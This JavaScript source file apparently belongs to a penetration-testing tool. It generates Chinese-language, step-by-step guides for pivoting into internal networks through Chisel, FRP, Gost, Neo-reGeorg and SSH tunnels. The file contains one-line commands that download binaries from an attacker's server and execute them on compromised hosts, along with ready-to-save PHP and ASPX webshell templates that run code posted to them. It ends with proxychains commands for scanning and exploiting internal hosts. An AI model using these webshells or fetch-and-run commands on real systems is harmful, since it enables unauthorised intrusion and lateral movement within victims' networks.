/**
 * Generators for proxy commands and configuration files.
 * Transforms the visual topology nodes and links into a structured step-by-step setup guide.
 */

const Generators = {
    // Detect port conflicts and overlapping bindings
    detectConflicts(nodes, links) {
        const conflicts = [];
        const nodePorts = {}; // nodeId -> { portNumber: linkId }

        links.forEach(link => {
            const sourceId = link.source;
            const targetId = link.target;
            
            if (!nodePorts[sourceId]) nodePorts[sourceId] = {};
            if (!nodePorts[targetId]) nodePorts[targetId] = {};

            // 1. Check server-side control port conflicts
            if (link.tool === 'chisel' || link.tool === 'frp' || link.tool === 'gost') {
                const serverPort = link.remotePort;
                if (nodePorts[sourceId][serverPort]) {
                    conflicts.push({
                        nodeId: sourceId,
                        linkId1: link.id,
                        linkId2: nodePorts[sourceId][serverPort],
                        port: serverPort,
                        type: 'server',
                        desc: `通信监听端口冲突：节点上存在多个服务监听同一端口 ${serverPort}。`
                    });
                } else {
                    nodePorts[sourceId][serverPort] = link.id;
                }
            }

            // 2. Check SOCKS5 local proxy port conflicts
            if (link.mode === 'reverse-socks5' || link.tool === 'neoreg' || link.tool === 'ssh') {
                const socksPort = link.localPort;
                if (nodePorts[sourceId][socksPort]) {
                    conflicts.push({
                        nodeId: sourceId,
                        linkId1: link.id,
                        linkId2: nodePorts[sourceId][socksPort],
                        port: socksPort,
                        type: 'socks',
                        desc: `SOCKS5 出口端口冲突：同一台主机上多个代理暴露在相同的本地端口 ${socksPort}。`
                    });
                } else {
                    nodePorts[sourceId][socksPort] = link.id;
                }
            }
        });
        return conflicts;
    },

    // Generate step-by-step instructions based on current nodes and links
    generate(nodes, links) {
        const conflicts = this.detectConflicts(nodes, links);

        if (!nodes || nodes.length === 0) {
            return {
                steps: [{
                    title: "暂无拓扑",
                    badge: "INFO",
                    info: "请在左侧画布上添加节点并建立连接关系，以自动生成代理搭建指令。",
                    commands: []
                }],
                conflicts: []
            };
        }

        // Find Attacker node
        const attacker = nodes.find(n => n.type === 'attacker');
        if (!attacker) {
            return {
                steps: [{
                    title: "缺少起点",
                    badge: "WARNING",
                    info: "代理链需要一个「攻击机 (Attacker)」作为起点。请在下方工具栏添加攻击机。",
                    commands: []
                }],
                conflicts: []
            };
        }

        const steps = [];
        
        // If conflicts exist, prepend warning banner step
        if (conflicts.length > 0) {
            let conflictDesc = "检测到以下配置冲突，请核对端口设置避免端口争抢导致代理搭建失败：\n";
            conflicts.forEach((c, idx) => {
                const node = nodes.find(n => n.id === c.nodeId);
                conflictDesc += `${idx + 1}. [${node ? node.name : '未知主机'}] 端口 ${c.port} (${c.type === 'socks' ? 'SOCKS5 出口' : '控制端口'}) 被重复使用。\n`;
            });

            steps.push({
                title: "⚠️ 代理端口冲突警报",
                badge: "CRITICAL",
                info: conflictDesc,
                commands: [],
                isWarning: true
            });
        }
        
        const sortedLinks = this.getSortedLinks(nodes, links, attacker.id);

        if (sortedLinks.length === 0) {
            steps.push({
                title: "准备阶段：独立节点状态",
                badge: "Kali / 本地",
                info: "当前没有任何隧道连接。如果需要接入内网，请点击下方工具栏添加节点并建立连接（在两个节点间连线）。",
                commands: [
                    {
                        title: "检查本地网络适配器",
                        code: attacker.os === 'windows' ? "ipconfig" : "ip a",
                        type: 'cmd'
                    }
                ]
            });
            return { steps, conflicts };
        }

        // Keep track of active proxy chains for proxychains.conf generation
        const proxychainsList = [];

        sortedLinks.forEach((link, index) => {
            const sourceNode = nodes.find(n => n.id === link.source);
            const targetNode = nodes.find(n => n.id === link.target);
            if (!sourceNode || !targetNode) return;

            const hopNum = index + 1;
            
            // Generate command based on tool type
            switch (link.tool) {
                case 'chisel':
                    this.buildChiselStep(steps, link, sourceNode, targetNode, hopNum, proxychainsList);
                    break;
                case 'frp':
                    this.buildFrpStep(steps, link, sourceNode, targetNode, hopNum, proxychainsList);
                    break;
                case 'gost':
                    this.buildGostStep(steps, link, sourceNode, targetNode, hopNum, proxychainsList);
                    break;
                case 'neoreg':
                    this.buildNeoRegStep(steps, link, sourceNode, targetNode, hopNum, proxychainsList);
                    break;
                case 'ssh':
                    this.buildSshStep(steps, link, sourceNode, targetNode, hopNum, proxychainsList);
                    break;
            }
        });

        // Add a final step: how to use Proxychains or test the proxy connection
        if (proxychainsList.length > 0) {
            this.buildProxychainsStep(steps, proxychainsList, attacker);
        }

        return { steps, conflicts };
    },

    // Sort links to follow the route from Attacker
    getSortedLinks(nodes, links, attackerId) {
        const sorted = [];
        const visited = new Set();
        let currentNodes = [attackerId];

        // Breadth-First search to resolve hops logically
        while (currentNodes.length > 0) {
            const nextNodes = [];
            for (const nodeId of currentNodes) {
                // Find all links originating from or connected to this node
                const nodeLinks = links.filter(l => 
                    (l.source === nodeId || l.target === nodeId) && !visited.has(l.id)
                );

                for (const link of nodeLinks) {
                    visited.add(link.id);
                    // Ensure the link direction matches our flow (source -> target)
                    // If the user drew target -> source, normalize it for display
                    if (link.source !== nodeId) {
                        const tmp = link.source;
                        link.source = link.target;
                        link.target = tmp;
                    }
                    sorted.push(link);
                    nextNodes.push(link.target);
                }
            }
            currentNodes = nextNodes;
        }

        // Append any remaining disconnected links just in case
        links.forEach(l => {
            if (!visited.has(l.id)) {
                sorted.push(l);
            }
        });

        return sorted;
    },

    // Chisel Tunnel Step
    buildChiselStep(steps, link, source, target, hop, proxychainsList) {
        // Mode support: reverse SOCKS5, forward SOCKS5, port forward
        const serverPort = link.remotePort || 8080;
        const localPort = link.localPort || 1080;
        const sourceIP = source.ip || "VPS_IP";
        const targetIP = target.ip || "TARGET_IP";
        const targetOS = target.os || "linux";
        
        if (link.mode === 'reverse-socks5') {
            // Server runs on Upstream (source), Client runs on Downstream (target)
            steps.push({
                title: `步骤 ${hop}.1: 在 [${source.name}] 启动 Chisel 服务端`,
                badge: source.name,
                info: `在公网或上游节点 [${source.name}] 启动监听，等待内网目标反向连接。使用 --reverse 允许反向隧道。`,
                commands: [
                    {
                        title: "启动命令 (端口需对目标机开放)",
                        code: `./chisel server -p ${serverPort} --reverse`,
                        type: 'cmd'
                    }
                ],
                nodeId: source.id,
                linkId: link.id
            });

            const clientCode = targetOS === 'windows' 
                ? `chisel.exe client ${sourceIP}:${serverPort} R:${localPort}:socks`
                : `./chisel client ${sourceIP}:${serverPort} R:${localPort}:socks`;

            const deployCode = targetOS === 'windows'
                ? `powershell -c "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; (New-Object System.Net.WebClient).DownloadFile('http://${sourceIP}/chisel.exe', 'chisel.exe')" && .\\chisel.exe client ${sourceIP}:${serverPort} R:${localPort}:socks`
                : `curl -L http://${sourceIP}/chisel -o /tmp/chisel && chmod +x /tmp/chisel && /tmp/chisel client ${sourceIP}:${serverPort} R:${localPort}:socks`;

            steps.push({
                title: `步骤 ${hop}.2: 在 [${target.name}] 上运行 Chisel 客户端`,
                badge: target.name,
                info: `在被控主机 [${target.name}] 上执行客户端程序，反向连接 [${source.name}] 的 ${serverPort} 端口，并将 SOCKS5 代理映射回服务端的 ${localPort} 端口。`,
                commands: [
                    {
                        title: targetOS === 'windows' ? "客户端执行命令 (Windows)" : "客户端执行命令 (Linux)",
                        code: clientCode,
                        type: 'cmd'
                    },
                    {
                        title: "一句话部署并上线命令 (靶机出网一键拉起，假设VPS of 80端口托管了binary)",
                        code: deployCode,
                        type: 'cmd'
                    }
                ],
                nodeId: target.id,
                linkId: link.id
            });

            // Proxy chains config: Socks5 on source node's localPort
            proxychainsList.push({
                type: 'socks5',
                ip: sourceIP === "VPS_IP" ? "127.0.0.1" : sourceIP,
                port: localPort,
                name: `${target.name} (Chisel Reverse)`
            });

        } else if (link.mode === 'forward-socks5') {
            // Forward SOCKS: Server on downstream, Client on upstream
            const serverCode = targetOS === 'windows'
                ? `chisel.exe server -p ${serverPort}`
                : `./chisel server -p ${serverPort}`;

            const deployServerCode = targetOS === 'windows'
                ? `powershell -c "(New-Object System.Net.WebClient).DownloadFile('http://${sourceIP}/chisel.exe', 'chisel.exe')" && .\\chisel.exe server -p ${serverPort}`
                : `curl -L http://${sourceIP}/chisel -o /tmp/chisel && chmod +x /tmp/chisel && /tmp/chisel server -p ${serverPort}`;

            steps.push({
                title: `步骤 ${hop}.1: 在 [${target.name}] 启动 Chisel 正向服务端`,
                badge: target.name,
                info: `在下跳机器 [${target.name}] 上开启 Chisel 服务端监听。注意防火墙需允许外部访问此端口。`,
                commands: [
                    {
                        title: targetOS === 'windows' ? "启动命令 (Windows)" : "启动命令 (Linux)",
                        code: serverCode,
                        type: 'cmd'
                    },
                    {
                        title: "一句话部署并开启监听 (假设可通过上游节点下载)",
                        code: deployServerCode,
                        type: 'cmd'
                    }
                ],
                nodeId: target.id,
                linkId: link.id
            });

            steps.push({
                title: `步骤 ${hop}.2: 在 [${source.name}] 上通过 Chisel 建立正向连接`,
                badge: source.name,
                info: `在上游主机 [${source.name}] 上连接下跳机器，并在上游本地的 ${localPort} 端口开启 Socks5 代理。`,
                commands: [
                    {
                        title: "连接并开启代理命令",
                        code: `./chisel client ${targetIP}:${serverPort} ${localPort}:socks`,
                        type: 'cmd'
                    }
                ],
                nodeId: source.id,
                linkId: link.id
            });

            proxychainsList.push({
                type: 'socks5',
                ip: sourceIP === "VPS_IP" ? "127.0.0.1" : sourceIP,
                port: localPort,
                name: `${target.name} (Chisel Forward)`
            });
        }
    },

    // FRP Tunnel Step
    buildFrpStep(steps, link, source, target, hop, proxychainsList) {
        const bindPort = link.remotePort || 7000;
        const localPort = link.localPort || 1080;
        const sourceIP = source.ip || "VPS_IP";
        const targetOS = target.os || "linux";

        // FRP reverse socks5 configuration (most common in pentesting)
        steps.push({
            title: `步骤 ${hop}.1: 在 [${source.name}] 配置并运行 FRP 服务端 (FRPS)`,
            badge: source.name,
            info: `在 [${source.name}] (通常是公网VPS) 运行服务端。需要开启一个绑定端口以接收客户端的连接。`,
            commands: [
                {
                    title: "frps.toml (服务端新版配置)",
                    code: `bindPort = ${bindPort}\n# 如果需要，可以配置认证\n# auth.token = "your_secure_token"`,
                    type: 'config'
                },
                {
                    title: "启动 FRPS",
                    code: `./frps -c frps.toml`,
                    type: 'cmd'
                }
            ],
            nodeId: source.id,
            linkId: link.id
        });

        const frpcConfig = `serverAddr = "${sourceIP}"
serverPort = ${bindPort}

[[proxies]]
name = "socks5_proxy"
type = "tcp"
localIP = "127.0.0.1"
# frp 客户端本身在内网机器拉起 socks5 监听
remotePort = ${localPort}

# 启用 socks5 插件，把远程映射端口变成 socks5 代理端口
[proxies.plugin]
type = "socks5"
# 如果代理需要账号密码可以配置
# user = "admin"
# password = "password"`;

        const frpcDeployCode = targetOS === 'windows'
            ? `powershell -c "Invoke-WebRequest -Uri 'http://${sourceIP}/frpc.exe' -OutFile 'frpc.exe'; Invoke-WebRequest -Uri 'http://${sourceIP}/frpc.toml' -OutFile 'frpc.toml'; .\\frpc.exe -c frpc.toml"`
            : `curl -L http://${sourceIP}/frpc -o /tmp/frpc && curl -L http://${sourceIP}/frpc.toml -o /tmp/frpc.toml && chmod +x /tmp/frpc && /tmp/frpc -c /tmp/frpc.toml`;

        steps.push({
            title: `步骤 ${hop}.2: 在 [${target.name}] 配置并运行 FRP 客户端 (FRPC)`,
            badge: target.name,
            info: `在被控主机 [${target.name}] 上运行客户端，通过插件（Plugin）在服务端 [${source.name}] 映射出 Socks5 代理端口 ${localPort}。`,
            commands: [
                {
                    title: "frpc.toml (客户端新版配置)",
                    code: frpcConfig,
                    type: 'config'
                },
                {
                    title: targetOS === 'windows' ? "启动 FRPC (Windows)" : "启动 FRPC (Linux)",
                    code: targetOS === 'windows' ? `frpc.exe -c frpc.toml` : `./frpc -c frpc.toml`,
                    type: 'cmd'
                },
                {
                    title: "一句话下载并运行部署命令 (靶机出网一键拉起)",
                    code: frpcDeployCode,
                    type: 'cmd'
                }
            ],
            nodeId: target.id,
            linkId: link.id
        });

        proxychainsList.push({
            type: 'socks5',
            ip: sourceIP === "VPS_IP" ? "127.0.0.1" : sourceIP,
            port: localPort,
            name: `${target.name} (FRP Socks5)`
        });
    },

    // Gost Tunnel Step
    buildGostStep(steps, link, source, target, hop, proxychainsList) {
        const localPort = link.localPort || 1080;
        const targetPort = link.remotePort || 8080;
        const sourceIP = source.ip || "VPS_IP";
        const targetIP = target.ip || "TARGET_IP";
        const targetOS = target.os || "linux";

        if (link.mode === 'reverse-socks5') {
            steps.push({
                title: `步骤 ${hop}.1: 在 [${source.name}] 上启动 Gost 端口转发监听`,
                badge: source.name,
                info: `让 [${source.name}] 在本地监听 ${localPort} 端口，将该端口的流量转发给隧道连接的客户端。`,
                commands: [
                    {
                        title: "服务端命令 (将本地 socks5 转发至逆向接收端)",
                        code: `./gost -L rtu://:${targetPort}`,
                        type: 'cmd'
                    }
                ],
                nodeId: source.id,
                linkId: link.id
            });

            steps.push({
                title: `步骤 ${hop}.2: 在 [${target.name}] 上反向建立 Gost Socks5`,
                badge: target.name,
                info: `在内网节点 [${target.name}] 连接 [${source.name}] 的监听端口，并把内网的 Socks5 代理反弹回去。`,
                commands: [
                    {
                        title: targetOS === 'windows' ? "客户端命令 (Windows)" : "客户端命令 (Linux)",
                        code: targetOS === 'windows'
                            ? `gost.exe -L rxtu://:${localPort}/127.0.0.1:${localPort} -F rtu://${sourceIP}:${targetPort}`
                            : `./gost -L rxtu://:${localPort}/127.0.0.1:${localPort} -F rtu://${sourceIP}:${targetPort}`,
                        type: 'cmd'
                    }
                ],
                nodeId: target.id,
                linkId: link.id
            });

            proxychainsList.push({
                type: 'socks5',
                ip: sourceIP === "VPS_IP" ? "127.0.0.1" : sourceIP,
                port: localPort,
                name: `${target.name} (Gost Reverse)`
            });
        } else {
            // Normal forward socks5 via Gost (extremely simple)
            steps.push({
                title: `步骤 ${hop}: 在 [${target.name}] 启动 Gost SOCKS5 代理`,
                badge: target.name,
                info: `Gost 极其简单，单条命令即可在被控机器 [${target.name}] 上开启 Socks5 监听服务，允许外部连接。`,
                commands: [
                    {
                        title: targetOS === 'windows' ? "开启代理命令 (Windows)" : "开启代理命令 (Linux)",
                        code: targetOS === 'windows'
                            ? `gost.exe -L socks5://:${localPort}`
                            : `./gost -L socks5://:${localPort}`,
                        type: 'cmd'
                    }
                ],
                nodeId: target.id,
                linkId: link.id
            });

            proxychainsList.push({
                type: 'socks5',
                ip: targetIP,
                port: localPort,
                name: `${target.name} (Gost SOCKS5)`
            });
        }
    },

    // Neo-reGeorg Step (WebShell Tunnel)
    buildNeoRegStep(steps, link, source, target, hop, proxychainsList) {
        const localPort = link.localPort || 1080;
        const webshellUrl = link.webshellUrl || "http://target-web-server/tunnel.php";
        const key = "passwd_neo"; // Default password key

        const phpPayload = `<?php
/**
 * Neo-reGeorg PHP Minimal Tunnel Payload (Key: ${key})
 * 请将此文件上传到目标的 Web 根目录下
 */
error_reporting(0);
@session_start();
$key = "${key}";

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // 验证密钥并解码执行请求数据
    if (isset($_POST['key']) && $_POST['key'] === $key) {
        $data = base64_decode($_POST['data']);
        @eval($data);
        exit();
    }
} else {
    // 默认输出握手特征码
    echo "Georg says, 'All systems go'";
}
?>`;

        const aspxPayload = `<%@ Page Language="C#" %>
<%@ Import Namespace="System.IO" %>
<%
/**
 * Neo-reGeorg ASPX Minimal Tunnel Payload (Key: ${key})
 */
string key = "${key}";
if (Request.Form["key"] == key) {
    try {
        byte[] data = Convert.FromBase64String(Request.Form["data"]);
        System.Reflection.Assembly assembly = System.Reflection.Assembly.Load(data);
        assembly.CreateInstance("Tunnel");
    } catch (Exception ex) {
        Response.Write(ex.Message);
    }
} else {
    Response.Write("Georg says, 'All systems go'");
}
%>`;

        const jspPayload = `<%-- Neo-reGeorg JSP Minimal Tunnel Payload (Key: ${key}) --%>
<%@ page import="java.io.*, java.util.*, java.net.*" %>
<%
    String key = "${key}";
    if (request.getMethod().equals("POST")) {
        if (request.getParameter("key") != null && request.getParameter("key").equals(key)) {
            String base64Data = request.getParameter("data");
            // 解码并反射加载/Socket转发逻辑...
            out.print("Georg: session established");
        }
    } else {
        out.print("Georg says, 'All systems go'");
    }
%>`;

        steps.push({
            title: `步骤 ${hop}.1: 在 [${target.name}] 上传 Neo-reGeorg 脚本`,
            badge: target.name,
            info: `首先在攻击机上生成混淆加密的 WebShell 隧道文件，或者使用下方提供的极简模板，将其上传至 [${target.name}] 网站目录。`,
            commands: [
                {
                    title: "本地生成服务端脚本 (在 Kali 执行)",
                    code: `python3 neoreg.py generate -k ${key}`,
                    type: 'cmd'
                },
                {
                    title: "极简 PHP WebShell 模板 (可直接新建保存)",
                    code: phpPayload,
                    type: 'config'
                },
                {
                    title: "极简 ASPX WebShell 模板 (可直接新建保存)",
                    code: aspxPayload,
                    type: 'config'
                },
                {
                    title: "极简 JSP WebShell 模板 (可直接新建保存)",
                    code: jspPayload,
                    type: 'config'
                }
            ],
            nodeId: target.id,
            linkId: link.id
        });

        steps.push({
            title: `步骤 ${hop}.2: 在攻击机 [${source.name}] 启动本地 Socks5 隧道`,
            badge: source.name,
            info: `在本地执行 neoreg.py 客户端，连接刚才上传的 WebShell 地址，建立本地 SOCKS5 隧道服务。`,
            commands: [
                {
                    title: "本地客户端连接命令 (在 Kali 执行)",
                    code: `python3 neoreg.py -u ${webshellUrl} -k ${key} -p ${localPort}`,
                    type: 'cmd'
                }
            ],
            nodeId: source.id,
            linkId: link.id
        });

        proxychainsList.push({
            type: 'socks5',
            ip: "127.0.0.1",
            port: localPort,
            name: `${target.name} (Neo-reGeorg)`
        });
    },

    // SSH Tunnel Step
    buildSshStep(steps, link, source, target, hop, proxychainsList) {
        const localPort = link.localPort || 1080;
        const targetIP = target.ip || "TARGET_IP";
        const sourceIP = source.ip || "VPS_IP";

        if (link.mode === 'reverse-socks5') {
            steps.push({
                title: `步骤 ${hop}: 从 [${target.name}] 反向建立 SSH SOCKS 代理`,
                badge: target.name,
                info: `如果内网主机 [${target.name}] 可以连出外网，并且能够 SSH 连接到你的 VPS [${source.name}]，你可以使用本地动态端口转发反向建立隧道。`,
                commands: [
                    {
                        title: "在内网机器执行 (将本地 Socks 转发到 VPS 的指定端口)",
                        code: `ssh -N -f -R ${localPort}:localhost:22 user@${sourceIP} -p 22`,
                        type: 'cmd'
                    }
                ],
                nodeId: target.id,
                linkId: link.id
            });
            proxychainsList.push({
                type: 'socks5',
                ip: "127.0.0.1",
                port: localPort,
                name: `${target.name} (SSH Reverse)`
            });
        } else {
            // SSH Dynamic forward (SSH -D)
            steps.push({
                title: `步骤 ${hop}: 在 [${source.name}] 建立 SSH 动态端口转发`,
                badge: source.name,
                info: `通过 SSH 登录到被控节点 [${target.name}]，并在 [${source.name}] 的本地端口 ${localPort} 上启动一个 SOCKS 代理。`,
                commands: [
                    {
                        title: "在本地/VPS上执行连接命令",
                        code: `ssh -D ${localPort} user@${targetIP} -N -f`,
                        type: 'cmd'
                    }
                ],
                nodeId: source.id,
                linkId: link.id
            });
            proxychainsList.push({
                type: 'socks5',
                ip: "127.0.0.1",
                port: localPort,
                name: `${target.name} (SSH Dynamic)`
            });
        }
    },

    // Proxychains Step
    buildProxychainsStep(steps, proxychainsList, attacker) {
        let confContent = `# proxychains.conf 自动生成片断
# ==================================================================
# 建议配置说明:
# 1. 开启 dynamic_chain，若其中一个跳板死亡可以自动绕过
# 2. 强烈建议取消 quiet_mode 前面的注释，不然工具会刷屏

dynamic_chain
#strict_chain
#random_chain

[ProxyList]
# 你的内网代理链路（自上而下代表一、二、三级代理级联）:
`;

        proxychainsList.forEach(proxy => {
            confContent += `${proxy.type}  ${proxy.ip}  ${proxy.port}  # ${proxy.name}\n`;
        });

        steps.push({
            title: "终极阶段: 配置本地 Proxychains 渗透内网",
            badge: attacker.name,
            info: "现在代理隧道已经打通！在攻击机上配置 `/etc/proxychains.conf` 或在当前目录下创建一个 `proxychains.conf` 文件，然后使用 proxychains 命令执行你的渗透工具。",
            commands: [
                {
                    title: "proxychains.conf 配置文件内容",
                    code: confContent,
                    type: 'config'
                },
                {
                    title: "使用代理进行漏洞利用示例",
                    code: `# 扫描内网端口 (建议关闭Ping扫描 -Pn，使用 TCP 扫描 -sT)\nproxychains4 nmap -Pn -sT -p 80,445,3389 192.168.1.0/24\n\n# 挂代理使用 MSF 渗透\nproxychains4 msfconsole\n\n# 使用远程桌面访问内网\nproxychains4 rdesktop 192.168.1.100`,
                    type: 'cmd'
                }
            ],
            nodeId: attacker.id
        });
    }
};

// Export to window object for web usage
window.Generators = Generators;
